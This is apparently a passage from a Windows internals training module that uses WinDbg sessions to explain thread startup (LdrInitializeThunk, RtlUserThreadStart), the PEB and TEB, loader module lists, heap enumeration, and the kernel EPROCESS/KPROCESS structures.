* [`CreateProcessWithTokenW`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw) is similar to `CreateProcessAsUser` but only requires the `SE_IMPERSONATE_NAME` privilege. It is often used when the calling process already holds an impersonation token and wants to launch a process using it.

* [`CreateProcessWithLogonW`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithlogonw) creates a process using explicit credentials such as a username, password, and domain. It does not require special privileges, but the specified user must have permission to log on locally.

The system call `NtCreateThreadEx` is triggered following the invocation of APIs that create a thread in either the calling process or a target process.

* [`CreateThread`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread) creates a thread within the calling process's address space. It is the standard method for starting a local thread.

* [`CreateRemoteThread`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread) creates a thread in the memory space of another process and requires specific permissions on the target process.

* [`CreateRemoteThreadEx`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethreadex) is an extended version of `CreateRemoteThread` that allows specifying additional attributes, such as processor group affinity.

* [`RtlCreateUserThread`](https://ntdoc.m417z.com/rtlcreateuserthread) is an `undocumented` function residing in `ntdll.dll` used to create a thread in another process. It offers more precise control (i.e., modulation of the thread's stack max size) but is reserved for advanced scenarios.

For every newly created thread in a Windows process, execution begins with the undocumented internal function `LdrInitializeThunk`. This function is responsible for performing essential thread initialization tasks, such as setting up the thread's [thread-local storage (TLS)](https://en.wikipedia.org/wiki/Thread-local_storage). It also handles the loading and initialization of any required DLLs, including resolving their exports and imports if they are not already loaded.

```cpp
NTAPI LdrInitializeThunk(
    _In_ PCONTEXT ContextRecord,
    _In_ PVOID Parameter
);
```

For this same reason, when we launch a process to debug from WinDbg, the first function where the breakpoint is hit is `LdrInitializeThunk`. The debugger breaks at one of the earliest points in the process initialization sequence.

Here, we will launch a simple `notepad.exe` process to debug in WinDbg via "`File`" → "`Start Debugging`" → "`Launch executable`" or "`Launch executable (advanced)`".

![WinDbg interface showing "Start debugging" screen. "Launch executable" option selected, with file explorer open to select "notepad.exe" from C:\Windows\System32.](images/module-311-017.png)

```shell
(14d0.12f4): Break instruction exception - code 80000003 (first chance)
ntdll!LdrpDoDebuggerBreak+0x30:
00007ffc`a7600910 cc              int     3
0:000> k
 # Child-SP          RetAddr               Call Site
00 00000046`f07df2b0 00007ffc`a7603d88     ntdll!LdrpDoDebuggerBreak+0x30
01 00000046`f07df2f0 00007ffc`a75a4deb     ntdll!LdrpInitializeProcess+0x1ec8
02 00000046`f07df710 00007ffc`a75a4c73     ntdll!LdrpInitialize+0x15f
03 00000046`f07df7b0 00007ffc`a75a4c1e     ntdll!LdrpInitialize+0x3b
04 00000046`f07df7e0 00000000`00000000     ntdll!LdrInitializeThunk+0xe
```

Once the thread is initialized, `LdrInitializeThunk` must transfer execution to the thread's entry point. To do this, it calls `NtContinue`, which takes a [context](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-context) structure as a parameter and applies it to the thread to update its execution state.

The instruction pointer (`RIP`) in the context is updated to point to `RtlUserThreadStart`. This can be verified by launching a program to debug in WinDbg (such as notepad.exe) via "`File`" → "`Start Debugging`" → "`Launch executable`" → "`Launch C:\Windows\System32\notepad.exe`".

```shell
0:000> bp ntdll!NtContinue

0:000> g
ModLoad: 00007ffc`a64d0000 00007ffc`a6500000   C:\Windows\System32\IMM32.DLL
Breakpoint 2 hit
ntdll!NtContinue:
00007ffc`a75cd8b0 4c8bd1          mov     r10,rcx

0:002> k
 # Child-SP          RetAddr               Call Site
00 0000005a`c255f698 00007ffc`a75a4c28     ntdll!NtContinue
01 0000005a`c255f6a0 00000000`00000000     ntdll!LdrInitializeThunk+0x18

0:002> dt _CONTEXT 0000005ac255f6f0 Rip
ntdll!_CONTEXT
   +0x0f8 Rip : 0x00007ffc`a7582680
   
0:002> u 0x00007ffc`a7582680 L1
ntdll!RtlUserThreadStart:
00007ffc`a7582680 4883ec78        sub     rsp,78h
```

`RtlUserThreadStart` is the routine that actually calls the user-defined `entry point` of the thread. This undocumented function has the following structure:

```cpp
NTAPI RtlUserThreadStart(
    _In_ PTHREAD_START_ROUTINE Function,
    _In_ PVOID Parameter
);
```

The thread's entry point is specified by the `Function` parameter of type `PTHREAD_START_ROUTINE`.

After `LdrInitializeThunk` completes initialization, execution passes to `RtlUserThreadStart`, which prepares the user-mode environment and calls the thread's start routine. 

The entry point of the first thread (also known as the `main thread`) is nothing more than the program's `main function`. As the first invocation of `RtlUserThreadStart` occurs after the initialization of the main thread, it proceeds to execute the program's entry point, which is its main function. This entry point is defined in the Optional Header of the PE image of `notepad.exe`. The entry point RVA can be obtained as follows with `dx` by interpreting the PE structures of notepad's image, whose base address here is `00007FF746B40000`, and e_lfanew is `0n256`:

```shell
0:000> dx ((nt!_IMAGE_NT_HEADERS64*)(0x00007ff7`46b40000+0n256))->OptionalHeader.AddressOfEntryPoint

<SNIP> : 0x23f40 [Type: unsigned long]
```

The RVA of the entry point of `notepad.exe` (which corresponds to its `main` function) is located at offset `0x23f40`. Its virtual address can thus be obtained by adding this RVA to the image's base address.


```shell
0:000> ? 00007ff7`46b40000 + 0x23f40
Evaluate expression: 140700019998528 = 00007ff7`46b63f40
```

In WinDbg, we are still at the process initialization stage, specifically at `LdrInitializeThunk`. A breakpoint is set on `ntdll!RtlUserThreadStart`, and then execution is resumed by pressing `g` to continue until the breakpoint is hit:

```shell
0:000> g

ModLoad: 00007ffc`a64d0000 00007ffc`a6500000   C:\Windows\System32\IMM32.DLL
Breakpoint 0 hit
ntdll!RtlUserThreadStart:
00007ffc`a7582680 4883ec78        sub     rsp,78h
```

Once the breakpoint is hit, the value of the `RCX` register, which is the first argument to `RtlUserThreadStart`, is displayed. It matches the previously calculated entry point address, i.e., `0x00007ff746b63f40`, confirming how the main thread executes the program's main function:

```shell
0:000> r rcx
rcx=00007ff746b63f40
```

This is also the reason why, if we inspect the call stack of any (`non-injected`) thread in WinDbg or Process Explorer, the thread's call stack will always begin with the `RtlUserThreadStart` function. This is because every thread begins its execution at an entry point, and this transition is managed by `RtlUserThreadStart`. Each thread can then create additional threads, which will also start execution from their respective entry points.

On WinDbg, we can view the call stacks of all threads at once using the command `~*k`.

```shell
0:001> ~*k

<SNIP>

   7  Id: 1294.168 Suspend: 1 Teb: 000000e8`28cab000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 000000e8`291ff6d8 00007ffc`a4f21b40     ntdll!NtWaitForMultipleObjects+0x14
<SNIP>
05 000000e8`291ffb30 00007ffc`a75826a1     KERNEL32!BaseThreadInitThunk+0x14
06 000000e8`291ffb60 00000000`00000000     ntdll!RtlUserThreadStart+0x21 <----


   8  Id: 1294.232c Suspend: 1 Teb: 000000e8`28cad000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 000000e8`2927f328 00007ffc`a4f21b40     ntdll!NtWaitForMultipleObjects+0x14
01 000000e8`2927f330 00007ffc`7f9cf56f     KERNELBASE!WaitForMultipleObjectsEx+0xf0
02 000000e8`2927f620 00007ffc`7f9ce6c3     
<SNIP>
KERNEL32!BaseThreadInitThunk+0x14
0a 000000e8`2927f9f0 00000000`00000000     ntdll!RtlUserThreadStart+0x21 <----


  13  Id: 1294.fe8 Suspend: 1 Teb: 000000e8`28cbb000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 000000e8`2957f648 00007ffc`a4f2434f     ntdll!NtRemoveIoCompletion+0x14
<SNIP>
04 000000e8`2957fa20 00007ffc`a75826a1     KERNEL32!BaseThreadInitThunk+0x14
05 000000e8`2957fa50 00000000`00000000      ntdll!RtlUserThreadStart+0x21  <----

<SNIP>
```

---
## The Process Environment Block (PEB)

When the kernel invokes the `NtCreateUserProcess` routine to start a new process, it subsequently calls `MiCreatePebOrTeb` to create the `Process Environment Block (PEB)` for the process and the `Thread Environment Block (TEB)` for each thread. 

The `PEB` is a user-mode structure that holds crucial information about the process’s execution environment, such as loaded modules, the process heap, and startup parameters. Its creation occurs after the process's virtual address space is established and kernel-mode structures like `EPROCESS` are initialized.

Although it resides in user-mode memory, the `PEB` is closely linked to the kernel-mode `EPROCESS` structure, which includes a pointer to the `PEB`. This design allows user-mode components to access process-specific information efficiently, without the need for kernel transitions.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><a href="https://learn.microsoft.com/en-us/windows/win32/api/winternl/ns-winternl-peb">Microsoft's documentation on the PEB</a> only exposes the documented fields of the Process Environment Block (PEB); however, it is much more comprehensive.</p>
    </div>
</div>

The entire `PEB` structure can be detailed in WinDbg by using the `dt` command. This mostly undocumented structure is defined by the `_PEB` structure:

```shell
0:026> dt ntdll!_PEB

ntdll!_PEB
   +0x000 InheritedAddressSpace : UChar
   +0x001 ReadImageFileExecOptions : UChar
   +0x002 BeingDebugged    : UChar
   +0x003 BitField         : UChar
   +0x003 ImageUsesLargePages : Pos 0, 1 Bit
   +0x003 IsProtectedProcess : Pos 1, 1 Bit
   +0x003 IsImageDynamicallyRelocated : Pos 2, 1 Bit
   +0x003 SkipPatchingUser32Forwarders : Pos 3, 1 Bit
   +0x003 IsPackagedProcess : Pos 4, 1 Bit
   +0x003 IsAppContainer   : Pos 5, 1 Bit
   +0x003 IsProtectedProcessLight : Pos 6, 1 Bit
   +0x003 IsLongPathAwareProcess : Pos 7, 1 Bit
    <SNIP>
```

The contents of the Process Environment Block (PEB) of the currently running process can also be obtained using the extension command `!peb`.

```shell
0:000> !peb

PEB at 0000005ba7609000
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            Yes
    ImageBaseAddress:         00007ff7e9a70000
    NtGlobalFlag:             0
    NtGlobalFlag2:            0
    Ldr                       00007ffb219963e0
    Ldr.Initialized:          Yes
    Ldr.InInitializationOrderModuleList: 00000211903a6b60 . 00000211903c0ca0
    Ldr.InLoadOrderModuleList:           00000211903ac6a0 . 00000211903c0dc0
    Ldr.InMemoryOrderModuleList:         00000211903ac6b0 . 00000211903c0dd0
                    Base TimeStamp                     Module
            7ff7e9a70000 65e49b0a Mar 03 16:45:14 2024 C:\Data\MyProgramDirectory\MyProgram.exe
            7ffb21810000 bced4b82 Jun 11 01:19:30 2070 C:\Windows\SYSTEM32\ntdll.dll
            7ffb202b0000 02f9f4d6 Aug 02 00:59:34 1971 C:\Windows\System32\KERNEL32.DLL
            7ffb1f180000 8c2ee5db Jul 11 23:02:19 2044 C:\Windows\System32\KERNELBASE.dll
    <SNIP>
```

One of the key members of the PEB structure is the `Loader Data`, defined by the `Ldr` member and its subcomponents. It is located at offset `0x18` and is of type `_PEB_LDR_DATA`.

```shell
0:026> dt nt!_PEB Ldr

ntdll!_PEB
   +0x018 Ldr : Ptr64 _PEB_LDR_DATA
```

The `PEB_LDR_DATA` provides information about loaded modules within a process. It includes lists of modules ordered by `load order`, `memory order`, and `initialization order`, among other details. 

Here, we are displaying the contents of the `PEB_LDR_DATA` structure at the memory address pointed to by the PEB's `Ldr` field:

```shell
0:026> dt nt!_PEB_LDR_DATA 00007ffecb1d53e0

ntdll!_PEB_LDR_DATA
   +0x000 Length           : 0x58
   +0x004 Initialized      : 0x1 ''
   +0x008 SsHandle         : (null) 
   +0x010 InLoadOrderModuleList : _LIST_ENTRY [ 0x000001fd`8c502b90 - 0x000001fd`a6795030 ]
   +0x020 InMemoryOrderModuleList : _LIST_ENTRY [ 0x000001fd`8c502ba0 - 0x000001fd`a6795040 ]
   +0x030 InInitializationOrderModuleList : _LIST_ENTRY [ 0x000001fd`8c502a10 - 0x000001fd`a6795050 ]
   +0x040 EntryInProgress  : (null) 
   +0x048 ShutdownInProgress : 0 ''
   +0x050 ShutdownThreadId : (null) 
```

After that, we access the `InMemoryOrderModuleList` member located at offset `0x20` within the `PEB_LDR_DATA` structure. This member is of type `LIST_ENTRY`, which is a doubly linked list containing both a `Flink` and a `Blink`. Each `Flink` points to the next module in memory load order, while each `Blink` points to the previous one.

```shell
0:018> dt nt!_LIST_ENTRY

ntdll!_LIST_ENTRY
   +0x000 Flink            : Ptr64 _LIST_ENTRY
   +0x008 Blink            : Ptr64 _LIST_ENTRY
```

```shell
0:026> dt -r nt!_LIST_ENTRY 00007ffecb1d53e0+0x20

ntdll!_LIST_ENTRY
 [ 0x000001fd`8c502ba0 - 0x000001fd`a6795040 ]
   +0x000 Flink            : 0x000001fd`8c502ba0 _LIST_ENTRY [ 0x000001fd`8c502a00 - 0x00007ffe`cb1d5400 ]
      +0x000 Flink            : 0x000001fd`8c502a00 _LIST_ENTRY [ 0x000001fd`8c507aa0 - 0x000001fd`8c502ba0 ]
         +0x000 Flink            : 0x000001fd`8c507aa0 _LIST_ENTRY [ 0x000001fd`8c508080 - 0x000001fd`8c502a00 ]
         +0x008 Blink            : 0x000001fd`8c502ba0 _LIST_ENTRY [ 0x000001fd`8c502a00 - 0x00007ffe`cb1d5400 ]
    <SNIP>
```

If we select the address of the second entry, which in this case is `0x000001fd8c502a00`, and cast it to a structure of type [`LDR_DATA_TABLE_ENTRY`](https://www.nirsoft.net/kernel_struct/vista/LDR_DATA_TABLE_ENTRY.html) to inspect its details, we should see information about the `Ntdll.dll` module, as `Ntdll.dll` is the second module loaded into memory by the Windows loader, right after the process's own image.

```shell
0:026> dt nt!_LDR_DATA_TABLE_ENTRY 0x1fd8c502a00

ntdll!_LDR_DATA_TABLE_ENTRY
	<SNIP>
   +0x030 DllBase          : 0x00000000`00216000 Void
   +0x038 EntryPoint       : 0x00000000`003c003a Void
   +0x040 SizeOfImage      : 0x8c500750
   +0x048 FullDllName      : _UNICODE_STRING "ntdll.dll"
   <SNIP>
```

Here is a detailed diagram showing how the `PEB_LDR_DATA` structure and its components are represented:

![Diagram of the Process Environment Block (PEB) structure. Shows PEB_LDR_DATA with lists: InLoadOrderModuleList, InMemoryOrderModuleList, InInitializationOrderModuleList. Includes LDR_DATA_TABLE_ENTRY for powershell.exe, ntdll.dll, and KERNEL32.dll, each with LIST_ENTRY containing Flink and Blink.](images/module-311-018.png)

We can use the `FromListEntry` function from [LINQ](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/using-linq-with-the-debugger-objects) in WinDbg to display the list in a more readable format. For example, we can choose to display the list of DLLs in the order they were loaded into memory. To do this, we retrieve the starting address of the doubly linked list, which in the following example is `000001bd13fc2bb0`.

```shell
0:006> !peb

PEB at 000000a52bf21000
	<SNIP>
    Ldr.InMemoryOrderModuleList:         000001bd13fc2bb0 . 000001bd1401f7d0
	<SNIP>
```

We can then pass this address to the `FromListEntry` function using the `dx` command, which allows us work with LINQ and debugger objects. When doing so, make sure to prefix the address with `0x`. In this example, we assign the result to the `@$modules` variable. We also instruct the debugger to treat each item in the doubly linked list as an `LDR_DATA_TABLE_ENTRY` structure.

```shell
0:006> dx @$modules = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)0x000001bd13fc2bb0, "nt!_LDR_DATA_TABLE_ENTRY", "InMemoryOrderLinks")   

    [0x0]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x1]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x2]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x3]            [Type: _LDR_DATA_TABLE_ENTRY]
	<SNIP>
```

Since each element in the list is of type `LDR_DATA_TABLE_ENTRY`, and this structure includes the `FullDllName` member, which provides the name of the DLL it describes, we can use the `Select` method to extract only specific members from the structure.

We use the `dx` command with the `-g` flag to display the selected output in a table format:

```shell
0:006> dx -g @$modules.Select(p => new { DllName = p.FullDllName.Buffer})
============================================================================
=           = (+) DllName                                                  =
============================================================================
= [0x0]     - 0x1bd13fc2860 : "C:\Windows\SYSTEM32\ntdll.dll"              =
= [0x1]     - 0x1bd13fc32c0 : "C:\Windows\System32\KERNEL32.DLL"           =
= [0x2]     - 0x1bd13fc39a0 : "C:\Windows\System32\KERNELBASE.dll"         =
= [0x3]     - 0x1bd13fc3600 : "C:\Windows\System32\GDI32.dll"              =
= [0x4]     - 0x1bd13fc5810 : "C:\Windows\System32\win32u.dll"             =
<SNIP>
```

Similarly, we can retrieve the base address and the entry point from each DLL described by the [`LDR_DATA_TABLE_ENTRY`](https://www.nirsoft.net/kernel_struct/vista/LDR_DATA_TABLE_ENTRY.html) structure.

```shell
0:006> dx -g @$modules.Select(p => new { DllName = p.FullDllName.Buffer, DllBase = p.DllBase, EntryPoint = p.EntryPoint })
====================================================================================================================
=           = (+) DllName                                                  = DllBase           = EntryPoint        =
====================================================================================================================
= [0x0]     - 0x1bd13fc2860 : "C:\Windows\SYSTEM32\ntdll.dll"              - 0x7ffca7530000    - 0x0               =
= [0x1]     - 0x1bd13fc32c0 : "C:\Windows\System32\KERNEL32.DLL"           - 0x7ffca6190000    - 0x7ffca61a76b0    =
= [0x2]     - 0x1bd13fc39a0 : "C:\Windows\System32\KERNELBASE.dll"         - 0x7ffca4ed0000    - 0x7ffca4ee67b0    =
= [0x3]     - 0x1bd13fc3600 : "C:\Windows\System32\GDI32.dll"              - 0x7ffca6250000    - 0x7ffca62549a0    =
= [0x4]     - 0x1bd13fc5810 : "C:\Windows\System32\win32u.dll"             - 0x7ffca53b0000    - 0x0               =
= [0x5]     - 0x1bd13fc5be0 : "C:\Windows\System32\gdi32full.dll"          - 0x7ffca4c10000    - 0x7ffca4c414f0    =
= [0x6]     - 0x1bd13fc6130 : "C:\Windows\System32\msvcp_win.dll"          - 0x7ffca4d30000    - 0x7ffca4d45390    =
```


#### Enumerating Heap Regions

The `PEB` also provides efficient access to information about a process's [heap memory](https://www.interviewcake.com/concept/java/process-heap). It contains three members that are specifically used to enumerate the heap regions of a process:

- `ProcessHeap`: Points to the first heap region of the process.

- `NumberOfHeaps`: Total number of memory regions allocated to the process heap.

- `ProcessHeaps`: First entry of an array of pointers, where each pointer references the address of a heap region within the process.

Here, for a `powershell.exe` process, there are 9 regions allocated for the heap, with the first region located at address `0x00000297975e0000`. The built-in variable `@$peb` returns the address of the PEB, which we interpret using the appropriate structure (`ntdll!_PEB`).


```shell
0:015> dt _PEB @$peb ProcessHeap
combase!_PEB
   +0x030 ProcessHeap : 0x00000297`975e0000 Void

0:015> dt _PEB @$peb NumberOfHeaps
combase!_PEB
   +0x0e8 NumberOfHeaps : 9

0:015> dt _PEB @$peb ProcessHeaps
combase!_PEB
   +0x0f0 ProcessHeaps : 0x00007ffc`a769ad40  -> 0x00000297`975e0000 Void
```

`0x00007ffca769ad40` is the first entry in a table of pointers. By walking through the rest of the entries with `dqs`, we obtain the addresses of all memory regions allocated for the process heap.

```shell
0:015> dqs 0x00007ffc`a769ad40 L9
00007ffc`a769ad40  00000297`975e0000
00007ffc`a769ad48  00000297`97550000
00007ffc`a769ad50  00000297`97850000
00007ffc`a769ad58  00000297`990c0000
00007ffc`a769ad60  00000297`992b0000
00007ffc`a769ad68  00000297`991e0000
00007ffc`a769ad70  00000297`991a0000
00007ffc`a769ad78  00000297`b1960000
00007ffc`a769ad80  00000297`b1f00000
```

---
## The Thread Environment Block (TEB)

For each newly created thread on Windows, after the kernel-mode thread structures are initialized, the kernel also creates a user-mode structure called the `Thread Environment Block (TEB)`. It stores key runtime and internal thread-specific data, including information about the thread's local storage.

When listing all threads of a process using the `~` command, it also returns the address of the `TEB` for each listed thread. The following example displays the threads of a `powershell.exe` process along with the address of each thread's `TEB`.

```shell
0:019> ~
   0  Id: 1884.550 Suspend: 1 Teb: 000000f0`61aab000 Unfrozen
   1  Id: 1884.189c Suspend: 1 Teb: 000000f0`61aad000 Unfrozen
   2  Id: 1884.14f4 Suspend: 1 Teb: 000000f0`61aaf000 Unfrozen
   3  Id: 1884.634 Suspend: 1 Teb: 000000f0`61ab1000 Unfrozen
   4  Id: 1884.2b84 Suspend: 1 Teb: 000000f0`61ab3000 Unfrozen
   5  Id: 1884.2958 Suspend: 1 Teb: 000000f0`61ab5000 Unfrozen
   6  Id: 1884.f5c Suspend: 1 Teb: 000000f0`61ab7000 Unfrozen
   7  Id: 1884.1c24 Suspend: 1 Teb: 000000f0`61ab9000 Unfrozen
   8  Id: 1884.dd4 Suspend: 1 Teb: 000000f0`61abb000 Unfrozen
   9  Id: 1884.2514 Suspend: 1 Teb: 000000f0`61abd000 Unfrozen
  10  Id: 1884.920 Suspend: 1 Teb: 000000f0`61ac1000 Unfrozen
  11  Id: 1884.ce0 Suspend: 1 Teb: 000000f0`61ac3000 Unfrozen
  <SNIP>
```

As shown in the example, each active thread has a unique TEB located at a distinct address. We can focus the debugger on a specific thread using the `~[ID]s` command and display some of the data from its `TEB` using the `!teb` command. 

```shell
0:019> ~1s
ntdll!NtWaitForWorkViaWorkerFactory+0x14:
00007ffc`a75d0ad4 c3              ret

0:001> !teb
TEB at 000000f061aad000
    ExceptionList:        0000000000000000
    StackBase:            000000f061980000
    StackLimit:           000000f06197e000
    SubSystemTib:         0000000000000000
    FiberData:            0000000000001e00
    ArbitraryUserPointer: 0000000000000000
    Self:                 000000f061aad000
    EnvironmentPointer:   0000000000000000
    ClientId:             0000000000001884 . 000000000000189c
    RpcHandle:            0000000000000000
    Tls Storage:          0000000000000000
    PEB Address:          000000f061aaa000
    LastErrorValue:       0
    LastStatusValue:      0
    Count Owned Locks:    0
    HardErrorMode:        0
```

These data include the limits of the memory space reserved for the thread's call stack (`StackBase` and `StackLimit`), the PID of the process to which the thread belongs (`ClientId`), and the process's `PEB`.

We can also display the contents of the `TEB` structure using `dx`, as WinDbg provides the built-in variable `@$teb`, which returns the `TEB` structure of the focused thread.


```shell
0:001> dx @$teb
@$teb                 : 0xf061aad000 [Type: _TEB *]
    [+0x000] NtTib            [Type: _NT_TIB]
    [+0x038] EnvironmentPointer : 0x0 [Type: void *]
    [+0x040] ClientId         [Type: _CLIENT_ID]
    [+0x050] ActiveRpcHandle  : 0x0 [Type: void *]
    [+0x058] ThreadLocalStoragePointer : 0x0 [Type: void *]
    [+0x060] ProcessEnvironmentBlock : 0xf061aaa000 [Type: _PEB *]
    [+0x068] LastErrorValue   : 0x0 [Type: unsigned long]
    [+0x06c] CountOfOwnedCriticalSections : 0x0 [Type: unsigned long]
    [+0x070] CsrClientThread  : 0x0 [Type: void *]
    [+0x078] Win32ThreadInfo  : 0x0 [Type: void *]
    [+0x080] User32Reserved   [Type: unsigned long [26]]
    [+0x0e8] UserReserved     [Type: unsigned long [5]]
    [+0x100] WOW32Reserved    : 0x0 [Type: void *]
    [+0x108] CurrentLocale    : 0x409 [Type: unsigned long]
    [+0x10c] FpSoftwareStatusRegister : 0x0 [Type: unsigned long]
    [+0x110] ReservedForDebuggerInstrumentation [Type: void * [16]]
    [+0x190] SystemReserved1  [Type: void * [30]]
    [+0x280] PlaceholderCompatibilityMode : 0 [Type: char]
    [+0x281] PlaceholderHydrationAlwaysExplicit : 0x0 [Type: unsigned 
	<SNIP>
```

---
## Kernel Structures

The Windows kernel (`ntoskrnl.exe`) is divided into two layers, each representing a level of abstraction: the `executive` layer and the `kernel` layer. The executive serves as the upper layer, while the kernel forms the lower layer.

#### Executive Layer

The Windows kernel executive layer provides interfaces that can be accessed from user-mode, such as system services invoked through system calls made via `ntdll.dll`. In brief, the executive layer is responsible, among many things, for managing the entire lifecycle of processes and threads, including their `creation`, `scheduling`, and `termination`. It also handles the [Security Reference Monitor (SRM)](https://ldapwiki.com/wiki/Wiki.jsp?page=Security%20Reference%20Monitor), which enforces access control by comparing the [Access Control Entries (ACEs)](https://learn.microsoft.com/en-us/windows-hardware/drivers/ifs/access-control-entry) of resources with the security tokens of processes attempting to access them. The SRM is also in charge of generating security audit messages. The executive maintains its own representation of a process through the [`EPROCESS`](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_EPROCESS) structure, which includes a pointer to the process’s security token. Each thread also has an executive layer structure called `ETHREAD`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Security tokens are assigned by the <a href="https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service">Local Security Authority (LSA).</a></p></div>
</div>

Additionally, the executive layer manages the Input/Output (I/O) Manager and dispatches Interrupt Request Packets (IRPs), which represent I/O operations, to the appropriate drivers. For example, a file creation request (`IRP_MJ_CREATE`) would be dispatched to the `ntfs.sys` driver, which handles NTFS file system logic in Windows. Each thread also has an executive layer structure called [`ETHREAD`](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_ETHREAD).

The `EPROCESS` and `ETHREAD` structures (with the "E" suffix for Executive) contain all the data related to their management within the executive layer.

#### Kernel Layer

The kernel layer manages more primitive and low-level oriented aspects separately and completely independently from the executive layer, such as [thread scheduling](https://www.geeksforgeeks.org/operating-systems/thread-scheduling/), [interrupt handling](https://en.wikipedia.org/wiki/Interrupt_handler), and synchronization.

This layer also abstracts hardware-specific details through the [Hardware Abstraction Layer (HAL)](https://en.wikipedia.org/wiki/Hardware_abstraction), allowing the operating system to run on various architectures without requiring significant modifications to the kernel or executive layers.

Similarly to the executive layer, the kernel layer has two key structures representing a process and a thread: `KPROCESS` and `KTHREAD`. These contain all the data related to their low-level management and the previously mentioned aspects.

Let us now examine some of these kernel structures that are created following a call to `NtCreateUserProcess` for process creation. Start a local kernel debugging session in WinDbg by selecting `File` -> `Start Debugging` -> `Attach to Kernel` -> `Local` -> `OK`. 

![WinDbg interface showing "Start debugging" screen. "Attach to kernel" option selected, with "Local" tab open for local kernel debugging.](images/module-311-019.png)

Once the local kernel debugging session is started, we are debugging the kernel of the machine we are working on. 

Launch a `powershell.exe` process and locate it using the `!process` command below. This command will return the kernel address of the kernel object representing the `powershell.exe` process.

```shell
lkd> !process 0 0 powershell.exe
PROCESS ffffba07396b4080
    SessionId: 2  Cid: 0578    Peb: 2fa7e8e000  ParentCid: 1784
    DirBase: acb98000  ObjectTable: ffffa30e12d12a80  HandleCount: 472.
    Image: powershell.exe
```

The kernel object address of the process is `ffffba07396b4080`. Set the debugging context to this process by using the `.process` command followed by this address, as follows:
	
```shell
lkd> .process ffffba07396b4080
Implicit process is now ffffba07`396b4080
```

It is important to note that both the `EPROCESS` and `KPROCESS` objects `share the same kernel address`. This is because the `KPROCESS` structure is embedded within the `EPROCESS` structure and is located at its very beginning (at offset `0x0`):

```shell
0:001> dt nt!_EPROCESS Pcb
ntdll!_EPROCESS
   +0x000 Pcb : _KPROCESS
```

We can interpret the process object address as an `EPROCESS` structure using the `dt` command:

```shell
lkd> dt _EPROCESS ffffba07396b4080

nt!_EPROCESS
   +0x000 Pcb              : _KPROCESS
   +0x438 ProcessLock      : _EX_PUSH_LOCK
   +0x440 UniqueProcessId  : 0x00000000`00000578 Void
   +0x448 ActiveProcessLinks : _LIST_ENTRY [ 0xffffba07`3bfa94c8 - 0xffffba07`3bf534c8 ]
   +0x458 RundownProtect   : _EX_RUNDOWN_REF
   +0x460 Flags2           : 0x200d000
   +0x460 JobNotReallyActive : 0y0
   +0x460 AccountingFolded : 0y0
   +0x460 NewProcessReported : 0y0
   +0x460 ExitProcessReported : 0y0
   +0x460 ReportCommitChanges : 0y0
   +0x460 LastReportMemory : 0y0
   +0x460 ForceWakeCharge  : 0y0
   +0x460 CrossSessionCreate : 0y0
   +0x460 NeedsHandleRundown : 0y0
   +0x460 RefTraceEnabled  : 0y0
   +0x460 PicoCreated      : 0y0
   
   <SNIP>
```

The structure contains a member named `ImageFileName` that holds the first 15 characters of the process name:

```shell
lkd> dt _EPROCESS ImageFileName

nt!_EPROCESS
   +0x5a8 ImageFileName : [15] UChar
```

Our goal is to display the names of all active processes on the system in a textual format. To achieve this, we can use the `FromListEntry` function, just as we did previously with loaded DLLs during user-mode debugging. The `EPROCESS` structure contains a member called `ActiveProcessLinks`, which is of type `LIST_ENTRY`. Its `Blink` member points to the `ActiveProcessLinks` field of the previous process’s `EPROCESS` structure, while its `Flink` member points to the same field in the next process. 

```shell
0:001> dt _EPROCESS  ActiveProcessLinks
ntdll!_EPROCESS
   +0x448 ActiveProcessLinks : _LIST_ENTRY
```

![Diagram showing EPROCESS structures for EngHost.exe, CalculatorApp.exe, and svchost.exe. Each has ActiveProcessLinks with Flink and Blink pointers connecting the processes.](images/module-311-020.png)

The head of this list is provided by the kernel global pointer `nt!PsActiveProcessHead`, which points to the process object of the `System` process:

```shell
lkd> dt nt!_EPROCESS poi(nt!PsActiveProcessHead)-0x448 ImageFileName
   +0x5a8 ImageFileName : [15]  "System"
```

This linking exists to maintain a doubly linked list of all active processes in the system, allowing the kernel to efficiently traverse, manage, and access process information. 

We can proceed as follows to iterate through and retrieve all `EPROCESS` objects for every process in the system. The list is assigned to the `@$processObjList` variable:

```shell
lkd> dx @$processObjList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")

    [0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS]
    [0x2]            [Type: _EPROCESS]
    [0x3]            [Type: _EPROCESS]
    [0x4]            [Type: _EPROCESS]
    [0x5]            [Type: _EPROCESS]
	<SNIP>
```

We can then count the number of processes using the LINQ `Count()` method.

```shell
lkd> dx @$processObjList.Count(),d

@$processObjList.Count(),d : 276
```

We can then choose to retrieve only the name of each process using the `Select` method:

```shell
lkd> dx @$processObjList.Select(e => (char*)e.ImageFileName)

@$processObjList.Select(e => (char*)e.ImageFileName)                
    [0x0]            : 0xffffba07344895e8 : "System" [Type: char *]
    [0x1]            : 0xffffba07344d6628 : "Registry" [Type: char *]
    [0x2]            : 0xffffba0737123628 : "smss.exe" [Type: char *]
    [0x3]            : 0xffffba073764c6e8 : "csrss.exe" [Type: char *]
    [0x4]            : 0xffffba0737e686e8 : "wininit.exe" [Type: char *]
